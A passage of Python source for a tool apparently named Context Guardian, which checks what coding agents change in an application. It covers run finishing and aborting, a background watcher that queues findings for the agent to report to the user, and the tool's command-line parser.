    elif errors:
        decision = "report"
        record["status"] = "UNRESOLVED"
        summary = (
            f"Error-level issues remain unresolved after {current_retries} retries." if current_retries
            else f"{len(errors)} error-level issue(s) in the profile, which this task did not change."
            if not edited_profile else f"{len(errors)} error-level issue(s) found."
        )
    else:
        decision = "report"
        record["status"] = "REPORTED"
        summary = (
            f"{len(warnings)} warning(s) for the user to decide on. "
            "Describe them and ask before changing anything."
        )

    partly_unverified = next(
        (gap["reason"] for gap in coverage_gaps if gap["code"] == "new-files-and-twins-unknown"), None
    )
    if partly_unverified:
        summary += f" New files and platform twins were not fully checked: {partly_unverified}."
    if issues and unverified:
        summary += f" Code changes were not checked, because git could not tell what changed: {unverified}"
    shared = bool((issues or untouched) and other_sessions_at_work(project, record))
    if issues and shared:
        summary += " " + SHARED_FOLDER_NOTE

    # Kept after a report as well: the map no longer shows the problem, and asking
    # again must not turn an import that is still broken into a clean result.
    if any(carryover.values()):
        record["impact_carryover"] = carryover
    else:
        record.pop("impact_carryover", None)
    save_run(project, record)

    return {
        "schema_version": 1,
        "run_id": run_id,
        "run_status": record["status"],
        "decision": decision,
        "retry_count": record.get("retry_count", 0),
        "summary": summary,
        # The agent is told, in the payload, what it is allowed to do with this.
        # A guardian that silently repairs things is a guardian the person cannot
        # audit, so a warning always routes through the user.
        "user_action_required": decision == "report",
        "agent_instruction": (
            "Describe these findings to the user in plain language and ask whether "
            "to fix them. Do not change anything on your own."
            if decision == "report"
            else "Tell the user in one sentence that this task was not checked, and why."
            if decision == "error"
            else "Check the features in untouched_features against this change before you answer."
            if untouched and not issues
            else ""
        ),
        **({"unverified": unverified} if unverified else {}),
        **({"partly_unverified": partly_unverified} if partly_unverified else {}),
        **({"other_sessions": True} if shared else {}),
        "error_count": len(errors),
        "warning_count": len(warnings),
        "changed_count": len(delta_files),
        "changed_files": delta_files[:REPORT_PATH_LIMIT],
        "context_files": context_changes,
        "issues": issues,
        "coverage_gaps": coverage_gaps,
        "selected_features": selected,
        "also_affected_features": also_affected,
        **({"also_depends_on_features": report["also_depends_on_features"]}
           if report and "also_depends_on_features" in report else {}),
        "untouched_features": untouched,
        "impacted_file_count": report.get("impacted_file_count", 0) if report else 0,
        "read": report.get("read", []) if report else [],
        "feature_validation": report.get("feature_validation", []) if report else [],
        "quick_commands": report.get("quick_commands", []) if report else [],
        "validation_level": validation_level,
        "validation_plan": report.get("validation_plan", []) if report else [],
        "map_refresh": map_refresh,
        "truncated": len(delta_files) > REPORT_PATH_LIMIT,
    }


def abort_run(project: Path, run_id: str, *, reason: str | None = None) -> dict[str, Any]:
    record = load_run(project, run_id)
    record["status"] = "ABORTED"
    record["abort_reason"] = reason or "user-aborted"
    save_run(project, record)
    return {
        "status": "ok",
        "run_id": run_id,
        "run_status": "ABORTED",
        "reason": record["abort_reason"],
    }


# ---------------------------------------------------------------------------
# Background watcher
#
# The hook design answers one question -- "is this turn finished cleanly?" --
# and it answers it inside the agent, which means every check is paid for in the
# agent's context. The watcher answers a different question: "has anything in
# this project gone wrong since I last looked?", and it answers it in a separate
# process on a timer.
#
# What that buys, precisely: detection costs the agent nothing. Scanning,
# diffing and twin comparison happen outside the conversation entirely. What it
# cannot buy is a free notification -- telling an agent something means putting
# words in its context, and words are tokens. So the watcher does all the
# looking and the hook says nothing at all unless the queue has something in it.
# A quiet project costs one file-existence check per turn.
# ---------------------------------------------------------------------------

WATCHER_RELATIVE_PATH = Path(".app-context/watcher.json")
DEFAULT_WATCH_INTERVAL = 20.0
MIN_WATCH_INTERVAL = 5.0
FINDINGS_HISTORY_LIMIT = 200


def finding_fingerprint(issue: dict[str, Any]) -> str:
    """Identify a finding by what it says, not when it was said.

    The same unsynchronised twin noticed on twelve consecutive scans is one
    finding, not twelve. Paths are part of the identity because the same code
    about different files is a different problem.
    """
    payload = json.dumps(
        {"code": issue.get("code"), "paths": sorted(issue.get("paths", []) or [])},
        sort_keys=True,
        ensure_ascii=False,
    )
    return hashlib.sha256(payload.encode("utf-8")).hexdigest()[:16]


def findings_path(project: Path) -> Path:
    """The queue of one project, in the user's configuration next to the approvals.

    What is in it is read to the agent as coming from Context Guardian. In the
    project folder, a downloaded repository could bring a queue of its own.
    """
    key = hashlib.sha256(_trust_key(project).encode("utf-8", errors="surrogateescape")).hexdigest()[:16]
    return trust_store_path().parent / "findings" / f"{key}.json"


def load_findings(project: Path) -> dict[str, Any]:
    path = findings_path(project)
    if not path.is_file():
        return {"schema_version": 1, "findings": []}
    try:
        data = json.loads(path.read_text(encoding="utf-8"))
    except (json.JSONDecodeError, OSError):
        return {"schema_version": 1, "findings": []}
    if not isinstance(data, dict) or not isinstance(data.get("findings"), list):
        return {"schema_version": 1, "findings": []}
    return data


def queue_findings(
    project: Path, issues: list[dict[str, Any]], *, complete: bool = False
) -> dict[str, Any]:
    """Add anything genuinely new to the queue. Returns what was added.

    `complete` says that `issues` is everything wrong right now. What is no
    longer among it has been solved and is forgotten, so that it is news again
    if it comes back.
    """
    store = load_findings(project)
    if complete:
        current = {finding_fingerprint(issue) for issue in issues}
        store["findings"] = [entry for entry in store["findings"] if entry["fingerprint"] in current]
    known = {entry["fingerprint"]: entry for entry in store["findings"]}
    added: list[dict[str, Any]] = []
    now = datetime.now(timezone.utc).isoformat()

    for issue in issues:
        fingerprint = finding_fingerprint(issue)
        if fingerprint in known:
            known[fingerprint]["last_seen"] = now
            continue
        entry = {
            "fingerprint": fingerprint,
            "first_seen": now,
            "last_seen": now,
            "delivered": False,
            "issue": issue,
        }
        store["findings"].append(entry)
        known[fingerprint] = entry
        added.append(entry)

    store["findings"] = store["findings"][-FINDINGS_HISTORY_LIMIT:]
    store["updated_at"] = now
    store["project"] = _trust_key(project)
    _write_json_atomic(findings_path(project), store)
    return {"added": added, "queued": [e for e in store["findings"] if not e["delivered"]]}


def drain_findings(project: Path, *, mark: bool = True) -> dict[str, Any]:
    """Hand over undelivered findings. This is the only thing the hook calls.

    `mark=False` peeks without consuming, which is what a person running the
    command by hand almost always wants.
    """
    store = load_findings(project)
    pending = [entry for entry in store["findings"] if not entry.get("delivered")]
    if mark and pending:
        for entry in pending:
            entry["delivered"] = True
        store["updated_at"] = datetime.now(timezone.utc).isoformat()
        _write_json_atomic(findings_path(project), store)
    return {
        "status": "ok",
        "count": len(pending),
        "findings": [entry["issue"] for entry in pending],
        "fingerprints": [entry["fingerprint"] for entry in pending],
        "agent_instruction": (
            "Context Guardian noticed these while you were working. Describe them "
            "to the user in plain language and ask whether to fix them. Do not "
            "change anything on your own."
            if pending
            else ""
        ),
    }


def _worktree_signature(project: Path) -> str:
    """A cheap fingerprint of the working tree, to skip unchanged scans."""
    try:
        paths = changed_files(project, None)
        paths += [item["path"] for item in uncommitted_context_files(project)]
    except Exception:
        return ""
    parts = []
    for path in paths:
        full = project / path
        try:
            stat = full.stat()
            parts.append(f"{path}:{int(stat.st_mtime)}:{stat.st_size}")
        except OSError:
            parts.append(f"{path}:missing")
    return hashlib.sha256("|".join(parts).encode("utf-8")).hexdigest()


def scan_once(
    project: Path,
    *,
    map_path: Path = MAP_RELATIVE_PATH,
    validation_level: str = "quick",
) -> dict[str, Any]:
    """One pass: look at the working tree, judge it, queue anything new."""
    delta_files = changed_files(project, None)
    issues, coverage_gaps, _report = evaluate_issues(
        project, delta_files, map_path=map_path, validation_level=validation_level,
        context_changes=uncommitted_context_files(project),
    )
    queued = queue_findings(project, issues, complete=True)
    return {
        "status": "ok",
        "changed_count": len(delta_files),
        "issue_count": len(issues),
        "new_count": len(queued["added"]),
        "pending_count": len(queued["queued"]),
        "coverage_gaps": coverage_gaps,
    }


def watcher_state(project: Path) -> dict[str, Any]:
    path = project / WATCHER_RELATIVE_PATH
    if not path.is_file():
        return {"running": False}
    try:
        data = json.loads(path.read_text(encoding="utf-8"))
    except (json.JSONDecodeError, OSError):
        return {"running": False}
    pid = data.get("pid")
    data["running"] = _process_alive(pid) if isinstance(pid, int) and not isinstance(pid, bool) else False
    return data


def _process_alive(pid: int) -> bool:
    """Whether `pid` runs, without ever signalling it.

    The PID comes from a file inside the repository. `os.kill(pid, 0)` only
    probes on POSIX; on Windows any signal terminates the process.
    """
    if pid <= 0:
        return False
    if os.name == "nt":
        try:
            import ctypes

            kernel32 = ctypes.windll.kernel32  # type: ignore[attr-defined]
            handle = kernel32.OpenProcess(0x1000, False, pid)  # PROCESS_QUERY_LIMITED_INFORMATION
            if not handle:
                return False
            try:
                code = ctypes.c_ulong()
                return bool(kernel32.GetExitCodeProcess(handle, ctypes.byref(code))) and code.value == 259
            finally:
                kernel32.CloseHandle(handle)
        except Exception:
            return False
    try:
        os.kill(pid, 0)
        return True
    except PermissionError:
        return True  # exists, owned by someone else
    except OSError:
        return False


def watch_project(
    project: Path,
    *,
    interval: float = DEFAULT_WATCH_INTERVAL,
    iterations: int | None = None,
    map_path: Path = MAP_RELATIVE_PATH,
) -> dict[str, Any]:
    """Watch until interrupted. `iterations` bounds it, which is how it is tested.

    Polling rather than inotify/FSEvents on purpose: no third-party dependency,
    identical behaviour on macOS and Linux, and a scan is cheap enough that a
    20-second beat is invisible. A scan is skipped outright when the working
    tree's signature has not moved.
    """
    interval = max(float(interval), MIN_WATCH_INTERVAL)
    state_path = project_write_path(project, WATCHER_RELATIVE_PATH)
    _write_json_atomic(
        state_path,
        {
            "pid": os.getpid(),
            "interval": interval,
            "started_at": datetime.now(timezone.utc).isoformat(),
            "project": str(project),
        },
    )

    scans = 0
    new_total = 0
    last_signature: str | None = None
    try:
        while iterations is None or scans < iterations:
            signature = _worktree_signature(project)
            if signature != last_signature:
                last_signature = signature
                try:
                    outcome = scan_once(project, map_path=map_path)
                    new_total += outcome["new_count"]
                except Exception as error:
                    # A watcher that dies on one bad scan is worse than one that
                    # logs and keeps its beat.
                    queue_findings(
                        project,
                        [
                            {
                                "code": "watcher-scan-failed",
                                "severity": "warning",
                                "message": f"Context Guardian watcher could not scan: {error}",
                                "paths": [],
                                "action": "Inspect the project manually; the watcher is still running.",
                            }
                        ],
                    )
            scans += 1
            if iterations is not None and scans >= iterations:
                break
            time.sleep(interval)
    except KeyboardInterrupt:
        pass
    finally:
        try:
            state_path.unlink(missing_ok=True)
        except OSError:
            pass

    return {"status": "ok", "scans": scans, "new_findings": new_total}


PROJECT_HELP = "application folder (default: the one this folder belongs to)"
# How `--help` lists the commands.
COMMAND_GROUPS = (
    ("Set up", ("bootstrap", "upgrade", "install", "uninstall", "doctor")),
    ("Every task (hooks do this in Claude Code and Gemini CLI)", ("begin", "finish", "status", "abort")),
    ("Ask", ("inspect", "preflight-intent", "query-map", "impact-map", "check-twins", "inspect-safety", "trust")),
    ("Map and profile upkeep", ("validate-profile", "build-map", "refresh-map", "check-map")),
    ("Background and hooks", ("watch", "watch-status", "scan", "findings", "hook")),
)


class _VersionAction(argparse.Action):
    def __call__(self, parser: argparse.ArgumentParser, *_: Any) -> None:
        print(f"{CLI_COMMAND} {_installer().package_version()}")
        parser.exit()


def _command_overview(texts: dict[str, str]) -> str:
    lines: list[str] = []
    for title, names in COMMAND_GROUPS:
        lines += [f"{title}:", *(f"  {name:<18}{texts[name]}" for name in names), ""]
    lines.append(f"Options of one command: {CLI_COMMAND} <command> --help")
    return "\n".join(lines)


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog=CLI_COMMAND, usage=f"{CLI_COMMAND} <command> [options]",
        description="Keeps coding agents inside an application's mapped features, rules and checks.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("--version", "-V", action=_VersionAction, nargs=0, help="show the installed version")
    # Listed by `_command_overview` instead: argparse knows no groups of commands.
    subparsers = parser.add_subparsers(
        dest="command", required=True, prog=CLI_COMMAND, metavar="<command>", help=argparse.SUPPRESS
    )

    inspect_parser = subparsers.add_parser("inspect", help="features, notes and checks for the current changes")
    inspect_parser.add_argument("--project", type=Path, help=PROJECT_HELP)
    inspect_parser.add_argument("--base", help="optional git base branch or revision")
    inspect_parser.add_argument("--map", dest="map_path", type=Path, default=MAP_RELATIVE_PATH, help="map file")
    inspect_parser.add_argument("--no-map", action="store_true", help="skip graph impact traversal")
    inspect_parser.add_argument("--depth", type=int, default=3, help="impact traversal depth")
    inspect_parser.add_argument(
        "--validation-level",
        choices=("quick", "full", "all"),
        default="quick",
        help="validation planning level",
    )

    validate_parser = subparsers.add_parser(
        "validate-profile", help="check .app-context/profile.json"
    )
    validate_parser.add_argument("--project", type=Path, help=PROJECT_HELP)

    build_map_parser = subparsers.add_parser(
        "build-map", help="build the map of the code from scratch"
    )
    build_map_parser.add_argument("--project", type=Path, help=PROJECT_HELP)
    build_map_parser.add_argument("--output", type=Path, default=MAP_RELATIVE_PATH, help="where to write the map")

    check_map_parser = subparsers.add_parser(
        "check-map", help="is the map up to date and complete?"
    )
    check_map_parser.add_argument("--project", type=Path, help=PROJECT_HELP)
    check_map_parser.add_argument("--map", dest="map_path", type=Path, default=MAP_RELATIVE_PATH, help="map file")

    refresh_map_parser = subparsers.add_parser(
        "refresh-map", help="bring the map up to date (finish does this itself)"
    )
    refresh_map_parser.add_argument("--project", type=Path, help=PROJECT_HELP)
    refresh_map_parser.add_argument("--map", dest="map_path", type=Path, default=MAP_RELATIVE_PATH, help="map file")
    refresh_map_parser.add_argument("--output", type=Path, default=MAP_RELATIVE_PATH, help="where to write the map")
    refresh_map_parser.add_argument("--path", action="append", default=None, help="file, relative to the project (repeatable)")

    query_map_parser = subparsers.add_parser(
        "query-map", help="what a file or symbol is linked to"
    )
    query_map_parser.add_argument("--project", type=Path, help=PROJECT_HELP)
    query_map_parser.add_argument("--map", dest="map_path", type=Path, default=MAP_RELATIVE_PATH, help="map file")
    query_map_parser.add_argument("--path", action="append", default=[], help="file, relative to the project (repeatable)")
    query_map_parser.add_argument("--symbol", action="append", default=[], help="function or class name (repeatable)")

    impact_map_parser = subparsers.add_parser(
        "impact-map", help="what a change to a file or symbol can reach"
    )
    impact_map_parser.add_argument("--project", type=Path, help=PROJECT_HELP)
    impact_map_parser.add_argument("--map", dest="map_path", type=Path, default=MAP_RELATIVE_PATH, help="map file")
    impact_map_parser.add_argument("--path", action="append", default=[], help="file, relative to the project (repeatable)")
    impact_map_parser.add_argument("--symbol", action="append", default=[], help="function or class name (repeatable)")
    impact_map_parser.add_argument("--depth", type=int, default=3, help="how many links to follow (0 to 8)")
    impact_map_parser.add_argument(
        "--direction",
        choices=("dependents", "dependencies", "both"),
        default="dependents",
        help="who uses it (default), what it uses, or both",
    )
    impact_map_parser.add_argument("--edge-kind", action="append", default=None,
                                   help="follow only this kind of link (repeatable): calls, contains, feature-owns, imports")

    begin_parser = subparsers.add_parser("begin", help="start a task: record the state of the working tree")
    begin_parser.add_argument("--project", type=Path, help=PROJECT_HELP)
    begin_parser.add_argument("--runtime", help="agent runtime identifier")
    begin_parser.add_argument("--session", dest="session_id", help="runtime session ID")
    begin_parser.add_argument("--turn", dest="turn_id", help="runtime turn ID")

    status_parser = subparsers.add_parser("status", help="what a started task has changed so far")
    status_parser.add_argument("--project", type=Path, help=PROJECT_HELP)
    status_parser.add_argument("--run", dest="run_id", help="the run_id that begin returned")

    finish_parser = subparsers.add_parser("finish", help="check what the task changed")
    finish_parser.add_argument("--project", type=Path, help=PROJECT_HELP)
    finish_parser.add_argument("--run", dest="run_id", help="the run_id that begin returned")
    finish_parser.add_argument("--max-retries", type=int, default=DEFAULT_MAX_RETRIES,
                               help="how often an error sends the agent back")
    finish_parser.add_argument("--map", dest="map_path", type=Path, default=MAP_RELATIVE_PATH, help="map file")
    finish_parser.add_argument(
        "--validation-level",
        choices=("quick", "full", "all"),
        default="quick",
        help="validation planning level",
    )

    abort_parser = subparsers.add_parser("abort", help="close a task without checking it")
    abort_parser.add_argument("--project", type=Path, help=PROJECT_HELP)
    abort_parser.add_argument("--run", dest="run_id", help="the run_id that begin returned")
    abort_parser.add_argument("--reason", help="reason for aborting")

    inspect_safety_parser = subparsers.add_parser(
        "inspect-safety", help="is a command safe to run without asking?"
    )
    inspect_safety_parser.add_argument("--command", dest="target_command", help="single command string to inspect")
    inspect_safety_parser.add_argument("--project", type=Path,
                                       help="project whose profile commands and package.json scripts are read")

    trust_parser = subparsers.add_parser(
        "trust",
        help="approve a command to run without asking, on this machine only",
    )
    trust_parser.add_argument("--project", type=Path, help=PROJECT_HELP)
    trust_action = trust_parser.add_mutually_exclusive_group(required=True)
    trust_action.add_argument("--command", dest="trust_command", help="command to approve, exactly as the profile lists it")
    trust_action.add_argument("--remove", dest="untrust_command", help="withdraw an approval")
    trust_action.add_argument("--list", action="store_true", help="show approved and requested commands")

    preflight_intent_parser = subparsers.add_parser(
        "preflight-intent", help="features and notes a task description points to"
    )
    preflight_intent_parser.add_argument("--project", type=Path, help=PROJECT_HELP)
    preflight_intent_parser.add_argument("--intent", required=True, help="natural language task intent or user prompt")
    preflight_intent_parser.add_argument("--map", dest="map_path", type=Path, default=MAP_RELATIVE_PATH, help="map file")
    preflight_intent_parser.add_argument(
        "--validation-level",
        choices=("quick", "full", "all"),
        default="quick",
        help="validation planning level",
    )

    check_twins_parser = subparsers.add_parser(
        "check-twins", help="iOS / Android counterparts changed together, or not"
    )
    check_twins_parser.add_argument("--project", type=Path, help=PROJECT_HELP)
    check_twins_parser.add_argument("--path", action="append", default=None, help="file, relative to the project (repeatable)")

    watch_parser = subparsers.add_parser(
        "watch",
        help="scan in the background until interrupted",
    )
    watch_parser.add_argument("--project", type=Path, help=PROJECT_HELP)
    watch_parser.add_argument("--interval", type=float, default=DEFAULT_WATCH_INTERVAL, help="seconds between scans")
    watch_parser.add_argument(
        "--iterations", type=int, default=None, help="stop after N scans (testing)"
    )
    watch_parser.add_argument("--map-path", type=Path, default=MAP_RELATIVE_PATH, help="map file")

    scan_parser = subparsers.add_parser(
        "scan", help="run one background scan now"
    )
    scan_parser.add_argument("--project", type=Path, help=PROJECT_HELP)

    watch_status_parser = subparsers.add_parser(
        "watch-status", help="is a background scan running for this project?"
    )
    watch_status_parser.add_argument("--project", type=Path, help=PROJECT_HELP)

    findings_parser = subparsers.add_parser(
        "findings", help="hand over what the background scan found"
    )
    findings_parser.add_argument("--project", type=Path, help=PROJECT_HELP)
    findings_parser.add_argument(
        "--peek",
        action="store_true",
        help="show pending findings without marking them delivered",
    )

    bootstrap_parser = subparsers.add_parser(
        "bootstrap", help="set up an application: profile, map, hooks"
    )
    bootstrap_target = bootstrap_parser.add_mutually_exclusive_group()
    bootstrap_target.add_argument("--project", type=Path, help="application to set up (default: the current folder)")
    bootstrap_target.add_argument(
        "--workspace", type=Path,
        help="folder above onboarded applications: hooks for agent sessions opened there",
    )
    bootstrap_parser.add_argument("--app-id", help="application ID")
    bootstrap_parser.add_argument("--display-name", help="display name")
    bootstrap_agents = bootstrap_parser.add_mutually_exclusive_group()
    bootstrap_agents.add_argument(
        "--agent", action="append", type=agent_id, choices=AGENT_IDS,
        help="write the integration files of this agent only (repeatable); all but Claude Code and "
             "Gemini CLI follow AGENTS.md; default: all",
    )
    bootstrap_agents.add_argument("--no-hooks", action="store_true", help="write no hooks and no AGENTS.md block")
    bootstrap_parser.add_argument("--dry-run", action="store_true", help="show what would be written, write nothing")

    upgrade_parser = subparsers.add_parser(
        "upgrade",
        help="bring an application set up earlier to this version",
    )
    upgrade_parser.add_argument("--project", type=Path, help=PROJECT_HELP)
    upgrade_parser.add_argument("--dry-run", action="store_true", help="report planned changes without writing")
    upgrade_parser.add_argument("--no-map", action="store_true", help="leave the generated map to the next finish")

    for command_parser in subparsers.choices.values():
        output = command_parser.add_mutually_exclusive_group()
        output.add_argument("--json", action="store_true", help="JSON output, the default unless this is a terminal")
        output.add_argument("--text", action="store_true", help="readable output, the default in a terminal")

    # Parsed by their own modules; listed here so they appear in --help.
    subparsers.add_parser(
        "hook",
        help="what Claude Code and Gemini CLI call (reads the event from stdin)",
        add_help=False,
    )
    for name, text in MACHINE_COMMANDS.items():
        subparsers.add_parser(name, help=text, add_help=False)

    parser.epilog = _command_overview({item.dest: item.help for item in subparsers._choices_actions})
    return parser


MACHINE_COMMANDS = {
    "install": "make the skill available to the agents on this machine (asks first)",
    "uninstall": "remove the skill from the agents, or the hooks from one application",
    "doctor": "check the installation and the current application",
}


def _run_hook(argv: list[str]) -> int:
    try:
        from . import runtime_connector
    except ImportError:  # run as a script from a clone, not as the installed package
        import runtime_connector
    return runtime_connector.main(argv)


def _installer() -> Any:
    try:
        from . import installer
    except ImportError:  # run as a script from a clone, not as the installed package
        import installer
    return installer


def _readable(command: str, result: dict[str, Any]) -> str:
    try:
        from . import terminal_text
    except ImportError:  # run as a script from a clone, not as the installed package
        import terminal_text
    return terminal_text.render(command, result)


def use_utf8_streams() -> None:
    """Paths and notes can hold any letter; the system's own encoding may not.

    `backslashreplace` keeps a file name that is not valid text from ending the
    command, and inside JSON it is still a valid escape.
    """
    for stream, errors in ((sys.stdin, "replace"), (sys.stdout, "backslashreplace"), (sys.stderr, "backslashreplace")):
        if hasattr(stream, "reconfigure"):
            stream.reconfigure(encoding="utf-8", errors=errors)


def _project_here(command: str) -> Path:
    """The application a command without `--project` is about."""
    here = Path.cwd().resolve()
    if command == "bootstrap":
        return here
    return next((folder for folder in (here, *here.parents) if (folder / PROFILE_RELATIVE_PATH).is_file()), here)


def _missing_run_error(command: str, project: Path) -> LifecycleError:
    open_runs = []
    for path in (project / RUNS_RELATIVE_PATH).glob("run-*.json"):
        try:
            record = load_run(project, path.stem)
        except LifecycleError:
            continue
        if isinstance(record, dict) and record.get("status") == "ACTIVE":
            open_runs.append((str(record.get("created_at")), path.stem))
    listed = ", ".join(f"{run_id} (started {started[:16]})" for started, run_id in sorted(open_runs, reverse=True)[:5])
    return LifecycleError(
        f"which task? Run: {CLI_COMMAND} {command} --run <run_id>. "
        + (f"Open tasks: {listed}" if listed else f"No task is open; {CLI_COMMAND} begin starts one.")
    )


def main(argv: list[str] | None = None) -> int:
    use_utf8_streams()
    argv = sys.argv[1:] if argv is None else argv
    if argv[:1] == ["hook"]:
        return _run_hook(argv[1:])
    if argv[:1] and argv[0] in MACHINE_COMMANDS:
        return _installer().main(argv)
    args = build_parser().parse_args(argv)
    as_text = args.text or (not args.json and sys.stdout.isatty())
    project = args.project.expanduser().resolve() if args.project else None
    try:
        # These two can do without a project.
        if project is None and not getattr(args, "workspace", None) and not getattr(args, "target_command", None):
            project = _project_here(args.command)
        if project is not None and not project.is_dir():
            raise MapError(f"there is no folder {project}; check the path given with --project")
        if args.command in ("status", "finish", "abort") and not args.run_id:
            raise _missing_run_error(args.command, onboarded_folder(project))
        if args.command in ("query-map", "impact-map") and not (args.path or args.symbol):
            raise MapError(f"name what to look up: {CLI_COMMAND} {args.command} --path <file> or --symbol <name>")
        if args.command == "build-map":
            map_data = build_application_map(project)
            destination = write_application_map(project, map_data, args.output)
            result = {
                "status": "ok",
                "map": str(destination),
                **map_data["summary"],
                "project_content_sha256": map_data["project_content_sha256"],
            }
        elif args.command == "check-map":
            map_data = load_application_map(project, args.map_path)
            freshness = check_map_freshness(project, map_data)
            map_file = (
                (project / args.map_path).resolve()
                if not args.map_path.is_absolute()
                else args.map_path.resolve()
            )
            node_ids = {n["id"] for n in map_data["nodes"]}
            result = {
                "status": "ok",
                "map": str(map_file),
                "freshness": freshness,
                "summary": map_data.get("summary", {}),
                "gap_count": len(map_data.get("coverage_gaps", [])),
                "reference_integrity": {
                    "dangling_edge_count": sum(
                        edge.get("from") not in node_ids
                        or (edge.get("to") not in node_ids and not (
                            edge.get("kind") == "imports" and edge.get("resolved") is False
                            and str(edge.get("to", "")).startswith("module:")))
                        for edge in map_data["edges"]),
                    "unresolved_module_import_count": sum(
                        edge.get("kind") == "imports" and edge.get("resolved") is False
                        and str(edge.get("to", "")).startswith("module:")
                        for edge in map_data["edges"]),
                    "missing_source_count": sum(
                        not (project / n["path"]).is_file()
                        for n in map_data["nodes"] if n.get("kind") == "file"
                        and _safe_repository_path(project, n.get("path", ""))),
                },
            }
        elif args.command == "refresh-map":
            existing_map = load_application_map(project, args.map_path)
            refreshed = refresh_application_map(project, existing_map, changed_paths=args.path)
            destination = write_application_map(project, refreshed, args.output)
            result = {
                "status": "ok",
                "map": str(destination),
                **refreshed["summary"],
                "project_content_sha256": refreshed["project_content_sha256"],
            }
        elif args.command in {"query-map", "impact-map"}:
            map_data = load_application_map(project, args.map_path)
            if args.command == "query-map":
                result = query_application_map(
                    map_data, paths=args.path, symbols=args.symbol
                )
            else:
                result = impact_application_map(
                    map_data,
                    paths=args.path,
                    symbols=args.symbol,
                    depth=args.depth,
                    direction=args.direction,
                    edge_kinds=args.edge_kind,
                )
        elif args.command == "validate-profile":
            profile = load_profile(project)
            result = {
                "status": "ok",
                "app_id": profile["app_id"],
                "schema_version": SUPPORTED_SCHEMA_VERSION,
            }
        elif args.command == "begin":
            project = onboarded_folder(project)
            result = begin_run(
                project,
                runtime=args.runtime,
                session_id=args.session_id,
                turn_id=args.turn_id,
            )
            result["project"] = str(project)
        elif args.command == "status":
            result = get_run_status(onboarded_folder(project, args.run_id), args.run_id)
        elif args.command == "finish":
            result = finish_run(
                onboarded_folder(project, args.run_id),
                args.run_id,
                max_retries=args.max_retries,
                map_path=args.map_path,
                validation_level=getattr(args, "validation_level", "quick"),
            )
        elif args.command == "watch":
            result = watch_project(
                project,
                interval=args.interval,
                iterations=args.iterations,
                map_path=args.map_path,
            )
        elif args.command == "scan":
            result = scan_once(project)
        elif args.command == "watch-status":
            result = {"status": "ok", **watcher_state(project)}
        elif args.command == "findings":
            result = drain_findings(project, mark=not args.peek)
        elif args.command == "trust":
            if args.list:
                try:
                    requested = sorted(requested_trusted_commands(load_profile(project)))
                except ProfileError:
                    requested = []
                approved = sorted(trusted_commands(None, project))
                result = {
                    "status": "ok",
                    "project": str(project),
                    "store": str(trust_store_path()),
                    "approved": approved,
                    "requested_not_approved": [c for c in requested if c not in approved],
                }
            elif args.trust_command:
                result = set_command_trust(project, args.trust_command, True)
            else:
                result = set_command_trust(project, args.untrust_command, False)
        elif args.command == "abort":
            result = abort_run(onboarded_folder(project, args.run_id), args.run_id, reason=args.reason)
        elif args.command == "inspect-safety":
            if getattr(args, "target_command", None):
                profile = None
                if project is not None:
                    try:
                        profile = load_profile(project)
                    except ProfileError:
                        profile = None
                result = command_safety(args.target_command, profile, project)
            else:
                profile = load_profile(project)
                commands_to_check: list[dict[str, Any]] = []
                cmds = profile.get("commands", {}) if isinstance(profile.get("commands"), dict) else {}
                for q in cmds.get("quick", []):
                    commands_to_check.append({"source": "global-quick", "level": "quick", **command_safety(q, profile, project)})
                for f in cmds.get("full", []):
                    commands_to_check.append({"source": "global-full", "level": "full", **command_safety(f, profile, project)})
                for feat in profile.get("features", []):
                    for v in feat.get("validation", []):
                        commands_to_check.append({"source": f"feature:{feat['id']}", "level": "feature", **command_safety(v, profile, project)})
                result = {
                    "status": "ok",
                    "app_id": profile["app_id"],
                    "inspected_count": len(commands_to_check),
                    "disallowed_count": len([c for c in commands_to_check if c["tier"] == "disallowed"]),
                    "requires_approval_count": len([c for c in commands_to_check if c["tier"] == "requires-approval"]),
                    "safe_count": len([c for c in commands_to_check if c["tier"] == "safe"]),
                    "commands": commands_to_check,
                }
        elif args.command == "preflight-intent":
            profile = load_profile(project)
            map_data = None
            map_path = args.map_path
            target_map = (
                (project / map_path).resolve()
                if not map_path.is_absolute()
                else map_path.resolve()
            )
            if target_map.is_file():
                try:
                    map_data = load_application_map(project, map_path)
                except MapError:
                    pass
            result = route_task_intent(
                project,
                profile,
                args.intent,
                map_data=map_data,
                validation_level=getattr(args, "validation_level", "quick"),
            )
        elif args.command == "check-twins":
            profile = None
            try:
                profile = load_profile(project)
            except ProfileError:
                pass
            target_files = args.path if args.path else changed_files(project, None)
            result = analyze_twin_synchronization(project, target_files, profile)
        elif args.command == "upgrade":
            result = upgrade_project(
                project,
                dry_run=args.dry_run,
                refresh_map=not args.no_map,
            )
        elif args.command == "bootstrap" and args.workspace:
            result = bootstrap_workspace(args.workspace, agents=args.agent, dry_run=args.dry_run)
        elif args.command == "bootstrap":
            result = bootstrap_project(
                project,
                app_id=getattr(args, "app_id", None),
                display_name=getattr(args, "display_name", None),
                setup_hooks=not getattr(args, "no_hooks", False),
                agents=args.agent,
                dry_run=args.dry_run,
            )
        else:
            profile = load_profile(project)
            files = changed_files(project, args.base)
            map_data = None
            map_status = "skipped" if getattr(args, "no_map", False) else "not-found"
            if not getattr(args, "no_map", False):
                map_path = args.map_path
                target_map = (
                    (project / map_path).resolve()
                    if not map_path.is_absolute()
                    else map_path.resolve()
                )
                if target_map.is_file():
                    try:
                        map_data = load_application_map(project, map_path)
                        map_status = "loaded"
                    except MapError:
                        map_status = "error"
            result = compact_report(
                project,
                profile,
                files,
                map_data=map_data,
                map_status=map_status,
                depth=args.depth,
                validation_level=getattr(args, "validation_level", "quick"),
                baseline={"commit": args.base} if args.base else None,
            )
            context_changes = uncommitted_context_files(project, args.base)
            if context_changes:
                result["context_files"] = context_changes
    except (ProfileError, MapError, LifecycleError, OSError) as exc:
        message = str(exc)
        if as_text:
            print(f"Error: {message}", file=sys.stderr)
        else:
            print(json.dumps({"status": "error", "error": message}, ensure_ascii=False, separators=(",", ":")))
        return 2

    if as_text:
        print(_readable(args.command, result))
    else:
        print(json.dumps(result, ensure_ascii=False, separators=(",", ":")))
    return 2 if result.get("status") == "not-onboarded" else 0


if __name__ == "__main__":
    sys.exit(main())
